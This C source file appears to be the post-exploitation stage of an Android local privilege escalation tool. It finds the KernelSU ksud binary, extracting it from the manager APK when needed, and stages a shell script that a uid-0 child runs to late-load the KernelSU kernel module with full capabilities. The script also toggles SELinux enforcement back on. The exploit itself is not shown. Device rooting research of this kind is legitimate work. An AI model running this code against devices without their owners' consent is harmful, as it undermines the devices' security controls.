/*
 * KernelSU handoff: full-capability path only.
 *
 * The EV_PWR chain gives the uid-0 child cap_bset = 0x01ffffffffff, so the
 * manager's own `ksud late-load` can do everything itself:
 *
 *   - lower kptr_restrict (CAP_SYS_ADMIN)
 *   - read /proc/kallsyms and bind imports
 *   - replace the vendor vermagic from /dev/kmsg
 *   - init_module (CAP_SYS_MODULE)
 *   - install /data/adb, apply policy, restart the manager
 *
 * There is no offline KO binder and no `loadko` fallback.  If the full
 * bounding set is absent, the script aborts instead of pretending to load.
 *
 * Device-test adaptation: ksud is resolved by the parent before the exploit.
 * The parent is the ordinary adb shell (uid 2000, u:r:shell:s0), which can read
 * /data/app (base.apk is 0644) and write /data/local/tmp, so materialisation
 * happens there and not in the uid-0 child (that domain cannot write
 * /data/local/tmp).  Order:
 *
 *   1. LPE_KSUD, used as-is when it passes ksu_path_usable()
 *   2. /data/local/tmp/ksud_path, first line, same checks
 *   3. the KernelSU manager app: <appdir>/lib/arm64/libksud.so, then
 *      <appdir>/lib/arm64/libksud_real.so; if both are unusable the real
 *      binary is extracted from base.apk (entry lib/arm64-v8a/libksud.so)
 *      into /data/local/tmp/.ksud_app and used from there.
 *
 * ksu_path_usable() rejects non-regular/non-executable files, files without
 * the ELF magic and the antimagica stub (the 600088-byte ELF whose body names
 * "libksud_real"), so neither the stub nor the all-zero libksud_real.so can be
 * executed.  The resolved path is baked into the staged script as KSUD_BAKED;
 * the script re-checks every candidate with its own shell helper because the
 * child runs in a different domain.  Script-side order is ksud_path ->
 * KSUD_ENV -> KSUD_BAKED -> /data/adb/ksud, /data/adb/ksu/bin/ksud,
 * /system/bin/ksud.  /data/local/tmp/ksud is no longer a default candidate.
 */
#include "wacom.h"

#define KSU_PKG_FILE   "/data/local/tmp/su_manager_pkg"
#define KSU_PATH_FILE  "/data/local/tmp/ksud_path"
#define KSU_SCRIPT     "/data/local/tmp/ksu_stage.sh"
#define KSU_APK_KSUD   "/data/local/tmp/.ksud_app"
#define KSU_DEFAULT_PKG "me.weishu.kernelsu"

/* The antimagica stub delegates to libksud_real.so, so the string only ever
 * appears in the stub (and in nothing worth running). */
#define KSU_NEEDLE     "libksud_real"
#define KSU_SCAN_BLOCK 65536U
#define KSU_CMD_TIMEOUT 5U
#define KSU_UNZIP_TIMEOUT 20U

static char g_ksu_root[256];
static char g_ksu_path[512];
static char g_ksu_source[16];
static int g_ksu_mat;
static int g_ksu_resolved;

static int appendf(char *buf, size_t cap, size_t *off, const char *fmt, ...)
{
    va_list ap;
    int n;

    if (*off >= cap)
        return -1;
    va_start(ap, fmt);
    n = vsnprintf(buf + *off, cap - *off, fmt, ap);
    va_end(ap);
    if (n < 0 || (size_t)n >= cap - *off)
        return -1;
    *off += (size_t)n;
    return 0;
}

/* Single-quote a value for /system/bin/sh.  Newlines and control bytes are
 * rejected before this is called. */
static int append_sh_quoted(char *buf, size_t cap, size_t *off, const char *v)
{
    if (appendf(buf, cap, off, "'") != 0)
        return -1;
    for (const unsigned char *p = (const unsigned char *)v; *p; p++) {
        if (*p == '\'') {
            if (appendf(buf, cap, off, "'\\''") != 0)
                return -1;
        } else {
            if (appendf(buf, cap, off, "%c", *p) != 0)
                return -1;
        }
    }
    return appendf(buf, cap, off, "'");
}

/* Present-and-safe environment defaults.  Reject anything that could split a
 * script line or smuggle control bytes; single quotes are escaped by
 * append_sh_quoted(). */
static int env_default(const char *name, const char **out)
{
    const char *v = getenv(name);
    size_t len;

    *out = NULL;
    if (!v || !*v)
        return 0;
    len = strlen(v);
    if (len > 1024)
        return -1;
    for (const unsigned char *p = (const unsigned char *)v; *p; p++) {
        if (*p == '\n' || *p == '\r' || *p < 0x20 || *p == 0x7f)
            return -1;
    }
    *out = v;
    return 0;
}

/* Test-only prefix for the absolute /data trees.  Accepted only as a plain
 * absolute path without ".." so a stray environment variable cannot redirect
 * the resolver outside the sandbox. */
static int root_default(const char **out)
{
    const char *v = NULL;

    *out = NULL;
    if (env_default("LPE_APP_ROOT", &v) != 0) {
        wlog("[!] ksu: invalid LPE_APP_ROOT (control byte or too long)\n");
        return -1;
    }
    if (!v)
        return 0;
    if (v[0] != '/' || strlen(v) >= sizeof(g_ksu_root) || strstr(v, "..")) {
        wlog("[!] ksu: ignoring LPE_APP_ROOT=%s\n", v);
        return 0;
    }
    *out = v;
    return 0;
}

static int ksu_join(char *out, size_t cap, const char *suffix)
{
    int n = snprintf(out, cap, "%s%s", g_ksu_root, suffix);

    return (n < 0 || (size_t)n >= cap) ? -1 : 0;
}

static void ksu_set(const char *path, const char *source)
{
    snprintf(g_ksu_path, sizeof(g_ksu_path), "%s", path ? path : "");
    snprintf(g_ksu_source, sizeof(g_ksu_source), "%s", source);
}

/* First line of a small text file, trailing CR/space removed. */
static int ksu_first_line(const char *file, char *out, size_t cap)
{
    int fd;
    size_t got = 0;

    out[0] = 0;
    fd = open(file, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return -1;
    while (got + 1 < cap) {
        char c;
        ssize_t n = read(fd, &c, 1);

        if (n < 0) {
            if (errno == EINTR)
                continue;
            break;
        }
        if (n == 0)
            break;
        if (c == '\n')
            break;
        out[got++] = c;
    }
    close(fd);
    while (got > 0 && (out[got - 1] == '\r' || out[got - 1] == ' ' ||
                       out[got - 1] == '\t'))
        got--;
    out[got] = 0;
    return got > 0 ? 0 : -1;
}

/* Substring scan for a binary file, 64 KiB blocks with a needle-1 overlap so a
 * match straddling a boundary is still found. */
static int ksu_file_has(const char *file, const char *needle)
{
    static unsigned char buf[KSU_SCAN_BLOCK + 64];
    size_t nl = strlen(needle);
    size_t keep = 0;
    int fd;

    fd = open(file, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    for (;;) {
        ssize_t n = read(fd, buf + keep, KSU_SCAN_BLOCK);
        size_t tot, i;

        if (n < 0) {
            if (errno == EINTR)
                continue;
            close(fd);
            return 0;
        }
        if (n == 0)
            break;
        tot = keep + (size_t)n;
        for (i = 0; i + nl <= tot; i++) {
            if (memcmp(buf + i, needle, nl) == 0) {
                close(fd);
                return 1;
            }
        }
        keep = tot < nl - 1 ? tot : nl - 1;
        memmove(buf, buf + tot - keep, keep);
    }
    close(fd);
    return 0;
}

/* A ksud candidate by content: regular, non-empty, ELF magic, and not the
 * antimagica stub.  No X_OK: app-private libs under /data/app in lib/arm64 are
 * typically 0644 apk_data_file, and executability comes from materialising a
 * copy in KSU_APK_KSUD.  All-zero or truncated files fail the magic test. */
static int ksu_elf_ok(const char *path)
{
    unsigned char magic[4];
    struct stat st;
    int fd;
    ssize_t n;

    if (!path || !*path)
        return 0;
    if (stat(path, &st) != 0 || !S_ISREG(st.st_mode) || st.st_size <= 0)
        return 0;
    fd = open(path, O_RDONLY | O_CLOEXEC);
    if (fd < 0)
        return 0;
    n = read(fd, magic, sizeof(magic));
    close(fd);
    if (n != (ssize_t)sizeof(magic))
        return 0;
    if (magic[0] != 0x7f || magic[1] != 'E' || magic[2] != 'L' ||
        magic[3] != 'F')
        return 0;
    if (ksu_file_has(path, KSU_NEEDLE)) {
        wlog("[*] ksu: skip antimagica stub: %s\n", path);
        return 0;
    }
    return 1;
}

/* A path we may execute as-is: an override (LPE_KSUD, ksud_path) or a copy we
 * just materialised and chmod'ed. */
int ksu_path_usable(const char *path)
{
    if (!path || !*path)
        return 0;
    if (access(path, X_OK) != 0)
        return 0;
    return ksu_elf_ok(path);
}

/* An app-private library: content only, no X_OK. */
static int ksu_app_usable(const char *path)
{
    return ksu_elf_ok(path);
}

/* Run argv[0] with stdout captured.  execv covers the Android absolute path,
 * execvp the host-test PATH lookup. */
static volatile sig_atomic_t g_run_timed_out;

static void run_alarm_handler(int sig)
{
    (void)sig;
    g_run_timed_out = 1;
}

/* pm and unzip run before the exploit while the system is healthy, but a
 * wedged binder call must not stall the run. */
static void run_alarm(unsigned int secs)
{
    struct sigaction sa;

    memset(&sa, 0, sizeof(sa));
    sa.sa_handler = run_alarm_handler;
    sigemptyset(&sa.sa_mask);
    (void)sigaction(SIGALRM, &sa, NULL);
    g_run_timed_out = 0;
    (void)alarm(secs);
}

static void run_alarm_off(void)
{
    (void)alarm(0);
    (void)signal(SIGALRM, SIG_DFL);
}

static int ksu_run_capture(char *out, size_t cap, char *const argv[])
{
    int p[2], st = 0;
    pid_t pid;
    size_t got = 0;

    out[0] = 0;
    if (cap < 2 || pipe(p) != 0)
        return -1;
    pid = fork();
    if (pid < 0) {
        close(p[0]);
        close(p[1]);
        return -1;
    }
    if (pid == 0) {
        if (dup2(p[1], STDOUT_FILENO) < 0)
            _exit(127);
        close(p[0]);
        close(p[1]);
        execv(argv[0], argv);
        execvp(argv[0], argv);
        _exit(127);
    }
    close(p[1]);
    run_alarm(KSU_CMD_TIMEOUT);
    while (got + 1 < cap) {
        ssize_t n = read(p[0], out + got, cap - 1 - got);

        if (n < 0) {
            if (errno == EINTR && !g_run_timed_out)
                continue;
            break;
        }
        if (n == 0)
            break;
        got += (size_t)n;
    }
    out[got] = 0;
    close(p[0]);
    if (g_run_timed_out)
        (void)kill(pid, SIGKILL);
    for (;;) {
        if (waitpid(pid, &st, 0) >= 0)
            break;
        if (errno == EINTR && !g_run_timed_out)
            continue;
        run_alarm_off();
        out[0] = 0;
        return -1;
    }
    run_alarm_off();
    if (g_run_timed_out || !WIFEXITED(st) || WEXITSTATUS(st) != 0) {
        if (g_run_timed_out)
            wlog("[!] ksu: %s timed out after %us\n", argv[0],
                 KSU_CMD_TIMEOUT);
        out[0] = 0;
        return -1;
    }
    return 0;
}

/* `pm path <pkg>` prints "package:<apk>" per split; take the first. */
static int ksu_pm_apk(const char *pkg, char *out, size_t cap)
{
    char *const av[] = { (char *)"pm", (char *)"path", (char *)pkg, NULL };
    char buf[1024];
    char *p = buf;

    if (ksu_run_capture(buf, sizeof(buf), av) != 0)
        return -1;
    while (*p) {
        char *e = strchr(p, '\n');

        if (e)
            *e = 0;
        if (strncmp(p, "package:", 8) == 0) {
            const char *apk = p + 8;
            int n;

            while (*apk == ' ')
                apk++;
            n = snprintf(out, cap, "%s", apk);
            if (n <= 0 || (size_t)n >= cap) {
                out[0] = 0;
                return -1;
            }
            return 0;
        }
        if (!e)
            break;
        p = e + 1;
    }
    return -1;
}

/* "<pkg>-<suffix>" naming used by /data/app. */
static int ksu_pkg_dirent(const char *name, const char *pkg)
{
    size_t pl = strlen(pkg);

    return strncmp(name, pkg, pl) == 0 && name[pl] == '-';
}

static int ksu_base_apk(const char *dir, char *out, size_t cap)
{
    int n = snprintf(out, cap, "%s/base.apk", dir);

    if (n < 0 || (size_t)n >= cap)
        return -1;
    return access(out, R_OK) == 0 ? 0 : -1;
}

/* /data/app is a hash directory holding <pkg>-<suffix> directories, so walk
 * two levels; depth counts the remaining descent.  No hard-coded path. */
static int ksu_scan_app(const char *dir, const char *pkg, int depth,
                        char *out, size_t cap)
{
    DIR *d = opendir(dir);
    struct dirent *e;

    if (!d)
        return -1;
    while ((e = readdir(d)) != NULL) {
        char child[512];
        struct stat st;
        int n;

        if (e->d_name[0] == '.' && (e->d_name[1] == 0 ||
                                    (e->d_name[1] == '.' && e->d_name[2] == 0)))
            continue;
        n = snprintf(child, sizeof(child), "%s/%s", dir, e->d_name);
        if (n < 0 || (size_t)n >= sizeof(child))
            continue;
        if (stat(child, &st) != 0 || !S_ISDIR(st.st_mode))
            continue;
        if (ksu_pkg_dirent(e->d_name, pkg) &&
            ksu_base_apk(child, out, cap) == 0) {
            closedir(d);
            return 0;
        }
        if (depth > 0 && ksu_scan_app(child, pkg, depth - 1, out, cap) == 0) {
            closedir(d);
            return 0;
        }
    }
    closedir(d);
    return -1;
}

static int ksu_find_apk(const char *pkg, char *out, size_t cap)
{
    char appdir[512];

    if (ksu_pm_apk(pkg, out, cap) == 0 && access(out, R_OK) == 0) {
        wlog("[*] ksu: manager apk via pm: %s\n", out);
        return 0;
    }
    if (ksu_join(appdir, sizeof(appdir), "/data/app") != 0)
        return -1;
    if (ksu_scan_app(appdir, pkg, 1, out, cap) == 0) {
        wlog("[*] ksu: manager apk via /data/app: %s\n", out);
        return 0;
    }
    wlog("[!] ksu: manager apk not found for %s\n", pkg);
    return -1;
}

/* unzip -p <apk> lib/arm64-v8a/libksud.so > dst.  Returns 0 with dst written
 * only on a clean exit(0); the caller re-checks with ksu_path_usable(). */
static int ksu_unzip_entry(const char *apk, const char *dst)
{
    int fd, st = 0;
    pid_t pid;

    fd = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (fd < 0)
        return -1;
    pid = fork();
    if (pid < 0) {
        close(fd);
        return -1;
    }
    if (pid == 0) {
        char *const av[] = {
            (char *)"unzip", (char *)"-p", (char *)apk,
            (char *)"lib/arm64-v8a/libksud.so", NULL
        };

        if (dup2(fd, STDOUT_FILENO) < 0)
            _exit(127);
        close(fd);
        execv("/system/bin/unzip", av);
        execvp("unzip", av);
        _exit(127);
    }
    close(fd);
    run_alarm(KSU_UNZIP_TIMEOUT);
    for (;;) {
        pid_t w = waitpid(pid, &st, 0);

        if (w == pid)
            break;
        if (w < 0 && errno == EINTR && !g_run_timed_out)
            continue;
        if (w < 0 && errno == EINTR && g_run_timed_out) {
            (void)kill(pid, SIGKILL);
            while (waitpid(pid, &st, 0) < 0 && errno == EINTR)
                ;
            run_alarm_off();
            wlog("[!] ksu: unzip timed out after %us\n", KSU_UNZIP_TIMEOUT);
            return -1;
        }
        run_alarm_off();
        return -1;
    }
    run_alarm_off();
    return (WIFEXITED(st) && WEXITSTATUS(st) == 0) ? 0 : -1;
}

/* Copy an app-private library into KSU_APK_KSUD so it becomes executable
 * (0644 apk_data_file -> 0755 shell_data_file under /data/local/tmp). */
static int ksu_copy_file(const char *src, const char *dst)
{
    static unsigned char buf[65536];
    int in, out, rc = -1;

    in = open(src, O_RDONLY | O_CLOEXEC);
    if (in < 0)
        return -1;
    out = open(dst, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (out < 0) {
        close(in);
        return -1;
    }
    for (;;) {
        ssize_t n = read(in, buf, sizeof(buf));
        size_t done = 0;

        if (n < 0) {
            if (errno == EINTR)
                continue;
            goto out;
        }
        if (n == 0) {
            rc = 0;
            break;
        }
        while (done < (size_t)n) {
            ssize_t w = write(out, buf + done, (size_t)n - done);

            if (w < 0) {
                if (errno == EINTR)
                    continue;
                goto out;
            }
            if (w == 0)
                goto out;
            done += (size_t)w;
        }
    }
out:
    if (close(out) != 0 && rc == 0)
        rc = -1;
    close(in);
    return rc;
}

/* App-side resolution.  In probe mode it reports the source it would use
 * (app-lib / app-real / apk-entry) and touches nothing; in run mode it copies
 * the chosen library to KSU_APK_KSUD + chmod 0755, or extracts the APK entry
 * when both lib/arm64 files are the stub / all zeroes. */
static int ksu_resolve_app(int materialize, const char *pkg)
{
    char apk[512], appdir[512], val[512], src[512], dst[512];
    const char *slash, *source = NULL;
    int n;

    dst[0] = 0;
    if (ksu_find_apk(pkg, apk, sizeof(apk)) != 0)
        return -1;
    slash = strrchr(apk, '/');
    if (slash) {
        size_t l = (size_t)(slash - apk);

        if (l >= sizeof(appdir))
            l = sizeof(appdir) - 1;
        memcpy(appdir, apk, l);
        appdir[l] = 0;
    } else {
        snprintf(appdir, sizeof(appdir), ".");
    }

    n = snprintf(val, sizeof(val), "%s/lib/arm64/libksud.so", appdir);
    if (n > 0 && (size_t)n < sizeof(val) && ksu_app_usable(val))
        source = "app-lib";
    if (!source) {
        n = snprintf(val, sizeof(val), "%s/lib/arm64/libksud_real.so",
                     appdir);
        if (n > 0 && (size_t)n < sizeof(val) && ksu_app_usable(val))
            source = "app-real";
    }

    if (source) {
        snprintf(src, sizeof(src), "%s", val);
        if (!materialize) {
            ksu_set(src, source);
            wlog("[*] ksu: ksud would come from app lib: %s\n", src);
            return 0;
        }
        if (ksu_join(dst, sizeof(dst), KSU_APK_KSUD) == 0 &&
            ksu_copy_file(src, dst) == 0 && chmod(dst, 0755) == 0 &&
            ksu_path_usable(dst)) {
            ksu_set(dst, source);
            g_ksu_mat = 1;
            wlog("[*] ksu: ksud materialized from app lib: %s -> %s\n",
                 src, dst);
            return 0;
        }
        wlog("[!] ksu: cannot materialize %s into " KSU_APK_KSUD "\n", src);
        if (dst[0])
            (void)unlink(dst);
        return -1;
    }

    if (ksu_join(dst, sizeof(dst), KSU_APK_KSUD) != 0)
        return -1;
    if (!materialize) {
        ksu_set(dst, "apk-entry");
        wlog("[*] ksu: ksud would be extracted from apk: %s\n", apk);
        return 0;
    }
    (void)unlink(dst);
    if (ksu_unzip_entry(apk, dst) == 0 && chmod(dst, 0755) == 0 &&
        ksu_path_usable(dst)) {
        ksu_set(dst, "apk-entry");
        g_ksu_mat = 1;
        wlog("[*] ksu: ksud from apk entry: %s\n", dst);
        return 0;
    }
    wlog("[!] ksu: apk extract failed: %s\n", apk);
    (void)unlink(dst);
    return -1;
}

/* Resolve ksud.  materialize=0 is read-only (probe): when the app layout is
 * the only source it reports "apk-entry" without extracting. */
int ksu_resolve(int materialize)
{
    const char *env_ksud = NULL, *env_pkg = NULL, *env_root = NULL;
    char pkg[512], fpath[512], val[512];

    if (g_ksu_resolved)
        return g_ksu_path[0] ? 0 : -1;
    g_ksu_resolved = 1;
    ksu_set("", "none");

    if (root_default(&env_root) == 0 && env_root) {
        size_t l = strlen(env_root);

        memcpy(g_ksu_root, env_root, l);
        g_ksu_root[l] = 0;
        while (l > 1 && g_ksu_root[l - 1] == '/')
            g_ksu_root[--l] = 0;
        wlog("[*] ksu: app root prefix %s\n", g_ksu_root);
    }

    if (env_default("LPE_KSUD", &env_ksud) != 0) {
        wlog("[!] ksu: invalid LPE_KSUD ignored\n");
        env_ksud = NULL;
    }
    if (env_default("LPE_PKG", &env_pkg) != 0) {
        wlog("[!] ksu: invalid LPE_PKG ignored\n");
        env_pkg = NULL;
    }

    /* Overrides are executed as-is, so they must be executable. */
    if (env_ksud) {
        if (ksu_path_usable(env_ksud)) {
            ksu_set(env_ksud, "env");
            wlog("[*] ksu: ksud from LPE_KSUD: %s\n", env_ksud);
            return 0;
        }
        wlog("[!] ksu: LPE_KSUD not usable: %s\n", env_ksud);
    }

    if (ksu_join(fpath, sizeof(fpath), KSU_PATH_FILE) == 0 &&
        ksu_first_line(fpath, val, sizeof(val)) == 0) {
        if (ksu_path_usable(val)) {
            ksu_set(val, "ksud_path");
            wlog("[*] ksu: ksud from " KSU_PATH_FILE ": %s\n", val);
            return 0;
        }
        wlog("[!] ksu: " KSU_PATH_FILE " not usable: %s\n", val);
    }

    if (env_pkg && strlen(env_pkg) < sizeof(pkg)) {
        snprintf(pkg, sizeof(pkg), "%s", env_pkg);
        wlog("[*] ksu: manager pkg from LPE_PKG: %s\n", pkg);
    } else if (ksu_join(fpath, sizeof(fpath), KSU_PKG_FILE) == 0 &&
               ksu_first_line(fpath, val, sizeof(val)) == 0 &&
               strlen(val) < sizeof(pkg)) {
        snprintf(pkg, sizeof(pkg), "%s", val);
        wlog("[*] ksu: manager pkg from " KSU_PKG_FILE ": %s\n", pkg);
    } else {
        snprintf(pkg, sizeof(pkg), "%s", KSU_DEFAULT_PKG);
        wlog("[*] ksu: manager pkg default: %s\n", pkg);
    }

    if (ksu_resolve_app(materialize, pkg) == 0)
        return 0;

    ksu_set("", "none");
    if (materialize)
        wlog("[!] ksu: cannot materialize ksud from the app; "
             "stage script will use standard paths\n");
    return -1;
}

const char *ksu_resolved_path(void)
{
    return g_ksu_path;
}

const char *ksu_resolved_source(void)
{
    return g_ksu_source;
}

int ksu_materialized(void)
{
    return g_ksu_mat;
}

/* Returns 0 only when the whole script is on disk, so a partial write cannot
 * be sourced later. */
int ksu_write_script(void)
{
    const char *env_pkg = NULL, *env_ksud = NULL;
    char *script;
    size_t off = 0, total;
    static const char path[] = KSU_SCRIPT;
    int fd, rc = 0;

    if (!g_ksu_resolved)
        (void)ksu_resolve(1);
    if (env_default("LPE_PKG", &env_pkg) != 0) {
        wlog("[!] ksu: invalid LPE_PKG (control/newline or too long)\n");
        return -1;
    }
    if (env_default("LPE_KSUD", &env_ksud) != 0) {
        wlog("[!] ksu: invalid LPE_KSUD (control/newline or too long)\n");
        return -1;
    }
    script = malloc(32768);
    if (!script)
        return -1;

    if (appendf(script, 32768, &off,
                "#!/system/bin/sh\n"
                "trap 'rm -f " KSU_SCRIPT "' 0\n"
                "echo \"[ksu] start uid=$(id -u) selinux=$(getenforce)\"\n"
                "grep -E '^(Cap|Seccomp)' /proc/self/status\n") != 0)
        goto build_fail;

    /* Shell-side re-check; the magic test avoids od (not linked in the lab
     * busybox): head|tr keeps the printable bytes of the first word, so a
     * truncated or all-zero file yields "" instead of ELF.  grep -a forces
     * text mode on binaries.  This runs in the uid-0 child, so it also covers
     * a file the parent could not read at resolve time. */
    if (appendf(script, 32768, &off,
                "ksud_usable() {\n"
                "  [ -f \"$1\" ] || return 1\n"
                "  [ -x \"$1\" ] || return 1\n"
                "  M=$(head -c 4 \"$1\" 2>/dev/null | "
                "tr -d '\\000-\\037\\177')\n"
                "  [ \"$M\" = ELF ] || { echo \"[ksu] not an ELF: $1\"; "
                "return 1; }\n"
                "  if grep -qa 'libksud_real' \"$1\" 2>/dev/null; then\n"
                "    echo \"[ksu] skip antimagica stub: $1\"\n"
                "    return 1\n"
                "  fi\n"
                "  return 0\n"
                "}\n") != 0)
        goto build_fail;

    if (appendf(script, 32768, &off, "PKG_ENV=") != 0 ||
        append_sh_quoted(script, 32768, &off,
                         env_pkg ? env_pkg : KSU_DEFAULT_PKG) != 0 ||
        appendf(script, 32768, &off, "\nKSUD_ENV=") != 0 ||
        append_sh_quoted(script, 32768, &off, env_ksud ? env_ksud : "") != 0 ||
        appendf(script, 32768, &off, "\nKSUD_BAKED=") != 0 ||
        append_sh_quoted(script, 32768, &off, g_ksu_path) != 0 ||
        appendf(script, 32768, &off, "\n") != 0)
        goto build_fail;

    if (appendf(script, 32768, &off,
                "PKG=$(head -n 1 " KSU_PKG_FILE " 2>/dev/null | tr -d '\\r')\n"
                "if [ -n \"$PKG\" ]; then\n"
                "  echo '[ksu] manager pkg from " KSU_PKG_FILE "'\n"
                "else\n"
                "  PKG=$PKG_ENV\n"
                "  echo '[ksu] manager pkg from LPE_PKG/default'\n"
                "fi\n"
                "if [ -z \"$PKG\" ]; then\n"
                "  echo '[ksu] manager package missing'; exit 1\n"
                "fi\n"
                "echo \"[ksu] manager pkg=$PKG\"\n"
                "KSUD=$(head -n 1 " KSU_PATH_FILE " 2>/dev/null | tr -d '\\r')\n"
                "if [ -n \"$KSUD\" ]; then\n"
                "  if ksud_usable \"$KSUD\"; then\n"
                "    echo \"[ksu] ksud from " KSU_PATH_FILE "=$KSUD\"\n"
                "  else\n"
                "    echo \"[ksu] " KSU_PATH_FILE " rejected: $KSUD\"\n"
                "    KSUD=\"\"\n"
                "  fi\n"
                "fi\n"
                "if [ -z \"$KSUD\" ] && [ -n \"$KSUD_ENV\" ]; then\n"
                "  if ksud_usable \"$KSUD_ENV\"; then\n"
                "    KSUD=$KSUD_ENV\n"
                "    echo \"[ksu] ksud from LPE_KSUD=$KSUD\"\n"
                "  else\n"
                "    echo \"[ksu] LPE_KSUD rejected: $KSUD_ENV\"\n"
                "  fi\n"
                "fi\n"
                "if [ -z \"$KSUD\" ] && [ -n \"$KSUD_BAKED\" ]; then\n"
                "  if ksud_usable \"$KSUD_BAKED\"; then\n"
                "    KSUD=$KSUD_BAKED\n"
                "    echo \"[ksu] ksud baked: $KSUD\"\n"
                "  else\n"
                "    echo \"[ksu] baked ksud rejected: $KSUD_BAKED\"\n"
                "  fi\n"
                "fi\n"
                "if [ -z \"$KSUD\" ]; then\n"
                "  for c in /data/adb/ksud /data/adb/ksu/bin/ksud "
                "/system/bin/ksud; do\n"
                "    if ksud_usable \"$c\"; then\n"
                "      KSUD=$c; echo \"[ksu] ksud found: $KSUD\"; break\n"
                "    fi\n"
                "  done\n"
                "fi\n"
                "if [ -z \"$KSUD\" ]; then\n"
                "  echo '[ksu] ksud missing (ksud_path, LPE_KSUD, baked, "
                "standard paths)'\n"
                "  echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
                "  exit 1\n"
                "fi\n"
                "echo \"[ksu] ksud=$KSUD version=$(\"$KSUD\" --version 2>&1 | head -1)\"\n"
                "CAPBND=$(sed -n 's/^CapBnd:[[:space:]]*//p' /proc/self/status)\n"
                "CAPEFF=$(sed -n 's/^CapEff:[[:space:]]*//p' /proc/self/status)\n"
                "echo \"[ksu] capbnd=$CAPBND capeff=$CAPEFF\"\n"
                "if [ \"$CAPBND\" != \"000001ffffffffff\" ]; then\n"
                "  echo '[ksu] full cap_bset missing; aborting'\n"
                "  echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
                "  exit 1\n"
                "fi\n"
                "\"$KSUD\" late-load --allow-shell --package-name \"$PKG\"; RC=$?\n"
                "echo \"[ksu] late-load rc=$RC\"\n"
                "i=0\n"
                "while [ $i -lt 100 ]; do\n"
                "  MODS=0\n"
                "  grep -q '^kernelsu ' /proc/modules 2>/dev/null && MODS=1\n"
                "  [ \"$MODS\" != \"0\" ] && break\n"
                "  sleep 0.2; i=$((i+1))\n"
                "done\n"
                "if [ \"$MODS\" = \"0\" ]; then\n"
                "  echo '[ksu] module not live after late-load; aborting'\n"
                "  echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
                "  exit 1\n"
                "fi\n"
                "echo '[ksu] module live'\n"
                "i=0\n"
                "while [ $i -lt 10 ]; do\n"
                "  KV=$(\"$KSUD\" debug version 2>&1 | grep 'Kernel Version:' | head -1)\n"
                "  echo \"[ksu] debug_version=$KV\"\n"
                "  case \"$KV\" in *\"Kernel Version: 0\"*) ;; *) break;; esac\n"
                "  sleep 0.2; i=$((i+1))\n"
                "done\n"
                "MODS=0\n"
                "grep -q '^kernelsu ' /proc/modules 2>/dev/null && MODS=1\n"
                "echo \"[ksu] modules_final=$MODS\"\n"
                "echo 1 > /sys/fs/selinux/enforce 2>/dev/null\n"
                "echo \"[ksu] enforce=$(getenforce)\"\n"
                "echo '[ksu] done'\n") != 0)
        goto build_fail;

    total = off;
    fd = open(path, O_WRONLY | O_CREAT | O_TRUNC | O_CLOEXEC, 0755);
    if (fd < 0) {
        wlog("[!] ksu: cannot open " KSU_SCRIPT " errno=%d\n", errno);
        free(script);
        return -1;
    }
    {
        size_t done = 0;

        while (done < total) {
            ssize_t n = write(fd, script + done, total - done);

            if (n < 0) {
                if (errno == EINTR)
                    continue;
                rc = -1;
                break;
            }
            if (n == 0) {
                rc = -1;
                break;
            }
            done += (size_t)n;
        }
        if (rc == 0 && done != total)
            rc = -1;
    }
    if (close(fd))
        rc = -1;
    if (rc == 0 && chmod(path, 0755))
        rc = -1;
    if (rc != 0) {
        wlog("[!] ksu: incomplete stage script write; removing\n");
        (void)unlink(path);
    } else {
        wlog("[*] ksu: staged " KSU_SCRIPT " (%zu bytes, 0755)\n", total);
    }
    free(script);
    return rc;

build_fail:
    wlog("[!] ksu: stage script buffer overflow\n");
    free(script);
    return -1;
}

/*
 * Run the script from the uid-0 child.  timer-native lets it inherit the
 * child's stdout, which is the app's log file, so the script's own lines land
 * in the log without any redirection here.
 */
int ksu_late_load(void)
{
    char *const envp[] = {
        (char *)"PATH=/system/bin:/system/xbin:/sbin:/vendor/bin",
        (char *)"HOME=/", (char *)"TMPDIR=/data/local/tmp",
        (char *)"ANDROID_DATA=/data", (char *)"ANDROID_ROOT=/system",
        NULL,
    };
    pid_t kw;
    int kst = 0;

    kw = fork();
    if (kw == 0) {
        char *const kav[] = { (char *)"sh",
                             (char *)KSU_SCRIPT, NULL };

        execve("/system/bin/sh", kav, envp);
        _exit(127);
    }
    if (kw < 0) {
        wlog("[!] ksu: fork failed errno=%d\n", errno);
        return -1;
    }
    while (waitpid(kw, &kst, 0) < 0) {
        if (errno != EINTR) {
            wlog("[!] ksu: waitpid failed errno=%d\n", errno);
            return -1;
        }
    }
    if (WIFEXITED(kst))
        wlog("[+] ksu: worker exit=%d\n", WEXITSTATUS(kst));
    else if (WIFSIGNALED(kst))
        wlog("[!] ksu: worker killed by signal %d\n", WTERMSIG(kst));
    else
        wlog("[+] ksu: worker status=%#x\n", kst);
    return (WIFEXITED(kst) && WEXITSTATUS(kst) == 0) ? 0 : -1;
}

/* Only remove the extracted copy when this run wrote it; a user-supplied
 * LPE_KSUD or an app-provided lib is never touched. */
void ksu_cleanup(void)
{
    char dst[512];

    (void)unlink(KSU_SCRIPT);
    if (g_ksu_mat) {
        if (ksu_join(dst, sizeof(dst), KSU_APK_KSUD) == 0)
            (void)unlink(dst);
        g_ksu_mat = 0;
    }
}
